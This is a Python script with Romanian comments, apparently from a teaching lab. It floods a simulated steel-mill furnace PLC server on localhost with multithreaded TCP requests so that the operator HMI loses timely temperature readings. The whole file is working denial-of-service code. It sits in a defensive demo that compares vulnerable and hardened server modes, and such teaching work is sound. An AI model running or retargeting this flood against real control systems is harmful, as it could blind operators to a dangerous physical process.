#!/usr/bin/env python3
"""
attacker.py - Atacator DoS: inunda serverul-PLC cu conexiuni/cereri
cat de repede poate, folosind mai multe fire (threads).

ATENTIE: a se folosi DOAR in laborator, impotriva propriului server,
pe localhost (127.0.0.1). Nu rulati impotriva sistemelor altora.

Exemple:
  python attacker.py --threads 100 --duration 20
  python attacker.py --threads 200 --duration 15
"""

import argparse
import socket
import threading
import time

HOST, PORT = "127.0.0.1", 5020
SOURCE_IP = "127.0.0.1"   # IP-ul sursa al atacatorului (se poate schimba cu --source)

sent = 0
lock = threading.Lock()
stop = False


def flood():
    """Deschide conexiuni la server cat de repede posibil si trimite cereri."""
    global sent
    payload = b"READ|1|FLOOD\n"
    while not stop:
        try:
            s = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
            s.settimeout(1.0)
            if SOURCE_IP != "127.0.0.1":
                # legam conexiunea la un IP sursa separat (ex. 127.0.0.2),
                # ca apararea sa poata distinge atacatorul de clientul legitim
                s.bind((SOURCE_IP, 0))
            s.connect((HOST, PORT))
            s.sendall(payload)
            try:
                s.recv(64)
            except Exception:
                pass
            s.close()
        except Exception:
            pass
        with lock:
            sent += 1


def main():
    global stop, SOURCE_IP
    ap = argparse.ArgumentParser()
    ap.add_argument("--threads", type=int, default=100, help="numar de fire de atac")
    ap.add_argument("--duration", type=float, default=20.0, help="durata atacului (s)")
    ap.add_argument("--source", default="127.0.0.1",
                    help="IP sursa al atacatorului (ex. 127.0.0.2 pentru demo rate limiting pe Linux)")
    args = ap.parse_args()
    SOURCE_IP = args.source

    print("=" * 66)
    print(" Simulare flood asupra PLC-ului cuptorului cu arc electric (Otelaria)")
    print("=" * 66)
    print(f" {args.threads} fire trimit cereri in bucla, timp de {args.duration:.0f}s, "
          f"catre {HOST}:{PORT}")
    print(f" IP sursa: {SOURCE_IP}")
    print(" Scop didactic: sa ocupe serverul, ca operatorul (HMI) sa nu mai")
    print(" primeasca la timp temperatura cuptorului.\n")
    threads = [threading.Thread(target=flood, daemon=True) for _ in range(args.threads)]
    t0 = time.time()
    for t in threads:
        t.start()

    try:
        while time.time() - t0 < args.duration:
            time.sleep(1.0)
            with lock:
                print(f"  [{time.time() - t0:4.0f}s] cereri trimise (total): {sent}")
    except KeyboardInterrupt:
        pass

    stop = True
    time.sleep(1.0)
    dur = time.time() - t0
    print("\n" + "=" * 66)
    print(" Simulare terminata")
    print("=" * 66)
    rate = sent / dur if dur else 0
    print(f" Cereri trimise total : {sent} in {dur:.1f}s (~{rate:.0f}/s)")
    print(" Vezi in terminalul serverului coloanele 'respinse/s' (mod aparat)")
    print(" sau 'servite/s' (mod vulnerabil) pentru efectul asupra PLC-ului,")
    print(" si rezultatele clientului (HMI) pentru impactul real asupra")
    print(" supravegherii cuptorului.")


if __name__ == "__main__":
    main()
